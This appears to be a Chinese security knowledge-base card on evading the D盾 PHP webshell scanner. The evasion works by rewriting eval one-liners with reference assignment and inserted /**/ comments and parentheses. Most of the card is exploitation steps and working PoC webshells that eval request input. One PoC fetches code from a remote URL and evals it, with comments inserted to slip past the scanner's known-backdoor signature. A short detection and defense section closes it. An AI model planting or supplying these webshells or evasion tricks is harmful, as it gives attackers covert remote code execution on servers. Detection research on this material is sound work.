---
id: web-php-rce-webshell-eval-reference-comment-paren-dshield-evasion
title: PHP eval 一句话绕过 D盾：eval($b=&$a) 引用赋值与 eval(/**/($a)) 注释+括号插入语法混淆（已知后门插 /**/ 从 5 级变 0 级）
type: scenario
domain: web
path: web/php/rce
technique: php-webshell-eval-reference-comment-paren-syntax-evasion
tags:
- php
- webshell
- evasion
- dshield
- eval
- obfuscation
- static-scan
- syntax
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1342
  verified_at: '2026-12-17T02:42:34+08:00'
  notes: 已对照原文全文与 7 张 D盾截图核对：eval($a) 4 级、eval($b=&$a) 1 级（45 字节）、call_user_func 取参+eval($a) 1 级、eval(/**/($a)) 0 检出、旧后门 print(eval(($c=$b))) 5 级（121 字节）、各 token 间插 /**/ 后 0 级均与截图一致；dedup_review 成立（与参数内部填充/嵌套块/substr 切片等既有卡机制与 PoC 不同）；原文未写受影响版本；未在本机复测
url: /docs/web/php/rce/web-php-rce-webshell-eval-reference-comment-paren-dshield-evasion/
draft: false
kb_aliases:
- eval($b=&$a)
- eval(/**/($a))
- eval 注释括号混淆
- eval 引用赋值免杀
- 已知后门 /**/ 混淆
- 一句话注释插入绕过 D盾
---

## 一句话结论

对 D盾 这类按 `eval(用户输入)` 特征与数据流匹配的 PHP webshell 静态查杀，仅改写 eval 调用点的参数表达式语法即可让特征失配：`$a=$_REQUEST[1]; eval($b=&$a);` 用引用赋值表达式作 eval 参数把 4 级「Eval后门」降到 1 级「可疑eval」；`eval(/**/($a))` 在 eval 与参数之间插入 `/**/` 注释并用括号包住变量，实测 0 检出；同一 `/**/` 插入手法套到已进特征库的旧后门（`print/**/(/**/eval(/**/($c=$b)/**/)/**/)`），可让「已知后门」5 级变 0 级。

## 原理

- **D盾 的匹配对象**：D盾 对「Eval后门」既看 `eval` 参数是否直接来自请求变量（`$a=$_REQUEST[1]; eval($a);` 报 4 级「Eval后门 {参数:$_REQUEST[1]}」），也看已入库后门的整段 token 签名（`$a=fopen('http://...'); ... print(eval(($c=$b)));` 报 5 级「已知后门」）。
- **引用赋值打断参数形态**：`eval($b=&$a)` 中 eval 的参数是表达式 `$b = &$a`（建立引用并取 `$a` 的值，语义上仍执行 `$a` 的内容）；前一句把 `$a` 从 `$_REQUEST[1]` 来，但扫描器只追到 `&$a`（截图：1 级「Eval后门 {参数:&$a}」），无法再直接还原成 `eval($_REQUEST[...])` 形态，4 级降到 1 级；作者称旧版规则曾为 0 级，规则更新后变 1 级。
- **注释与括号插入打断相邻 token**：PHP 里 `/**/` 与空白等价，`eval(/**/($a))` 等价于 `eval(($a))`，运行时语义不变；但源码文本里 `eval(` 与 `$a` 不再相邻，按相邻 token/正则匹配的规则失配。原文实测 `$a=call_user_func(function($u){return @$_REQUEST[$u];},'1'); eval(/**/($a));` 的写法 D盾 未扫出（0 检出），而改回 `eval($a);` 报 1 级。
- **已知后门同样可被 `/**/` 打散**：把 `/**/` 插到敏感 token 之间：`print/**/(/**/eval(/**/($c=$b)/**/)/**/);`、`$a=/**/fopen(...)` 等，运行时仍是同一调用序列，但连续签名（`print(eval(($c=$b)))` 之类）无法匹配，5 级「已知后门」降为 0 级。
- **为什么成立**：静态查杀在 token 文本层面做特征与浅层数据流匹配，而 `/**/` 是合法 PHP 空白、引用赋值是合法表达式——语法变换不改变运行时语义，却能打断扫描器的相邻 token 匹配与数据流推断。

## 触发条件

- 目标为 PHP，webshell 文件可落地并可被 PHP 解析（上传、写入、包含等前置环节独立）。
- 防护为静态文件查杀，且规则尚未收录这些写法（原文实测为 2019-03 的 D盾规则；后续版本可能已补）。
- 请求参数可控，`eval` 为语言构造器（PHP 各版本可用）。

## 利用步骤

1. 基线确认被查杀：`<?php $a=$_REQUEST[1]; eval($a); ?>` → D盾 4 级「Eval后门 {参数:$_REQUEST[1]}」。
2. 引用赋值变体：`<?php @$a=$_REQUEST[1]; eval($b=&$a); ?>` → 1 级「Eval后门 {参数:&$a}」（旧版曾 0 级）。
3. 注释+括号变体：`$a` 的获取方式（如 `call_user_func` 取参）不变，把调用点写成 `eval(/**/($a));` → D盾 0 检出。
4. 旧后门改造：在 `print`、`(`、`eval`、`(`、`$c=$b` 等 token 之间插 `/**/`，如 `print/**/(/**/eval(/**/($c=$b)/**/)/**/);` → 5 级「已知后门」变 0 级。
5. 用对应参数（如 `?1=phpinfo();`）确认执行正常；规则更新后需换未收录的语法变形。

## PoC

```php
<?php
// 基线：D盾 4 级「Eval后门 {参数:$_REQUEST[1]}」
$a = $_REQUEST[1];
eval($a);
?>
```

```php
<?php
// 引用赋值：D盾 1 级「Eval后门 {参数:&$a}」
@$a = $_REQUEST[1];
eval($b = &$a);
?>
```

```php
<?php
// 注释 + 括号：D盾 0 检出
$a = call_user_func(function($u){ return @$_REQUEST[$u]; }, '1');
eval(/**/($a));
?>
```

```php
<?php
// 已知后门（5 级）→ 各 token 间插 /**/（0 级）
$a = /**/fopen('http://www.xxx.com/s9mf.txt', 'r');
$b = '';
while (false != ($c = fread($a, 8080))) { $b .= $c; }
print/**/(/**/eval(/**/($c = $b)/**/)/**/);
fclose($a);
?>
```

说明：等级与截图对应 2019-03 的 D盾规则；未在本机复测，后续规则更新可能失效。

## 变体与关联

- **语法变形变体**：`eval(($a))`、`eval($x = $a)`、`eval($a ?? '')` 等不改变语义的表达式包裹同理，核心是让 `eval(...)` 的参数不与请求变量直接相邻；`/**/` 可换多行注释或额外空白。
- **原文杂谈**：几十字节的一句话可通过拼接字符串加大体积降到 0 级（参见 [[web-php-rce-webshell-junk-comment-nul-padding]]）；回调函数多的马易被 OpenRASP/WEBDIR+ 类检测杀，不用回调、改用字符串操作符写一句话更容易过（参见 [[web-php-rce-webshell-callback-blacklist-syntax-evasion-dshield]]）。
- **关联**：[[web-php-rce-webshell-eval-assert-argument-padding-substr-evasion]]（注释/冗余代码填充在 eval 参数字符串拼接内部，本卡是调用点 token 间插入）、[[web-php-rce-webshell-substr-split-concat-eval-dshield-evasion]]（参数切片拼接）、[[web-php-rce-webshell-extract-if-exists-predeclared-var-eval]]（变量覆盖 + eval 链）。
- **边界**：只是静态特征失配；RASP/行为监控在 eval 执行时仍可命中；D盾规则更新后需实测。

## 检测与防御

- **静态检测**：分析前先 token 化并忽略注释/空白（`/**/` 不改变 token 序列）；对 eval 参数做 AST/数据流分析，追踪引用赋值与括号包裹；保留已知后门的去注释规范化签名。
- **动态检测**：RASP/PHP hook eval 执行，记录实际执行的代码与请求来源。
- **防御**：上传目录禁止 PHP 解析、文件完整性监控、关闭不必要的动态执行面；静态查杀结果结合人工复核与动态验证（eval 是语言构造器，`disable_functions` 无法禁用）。
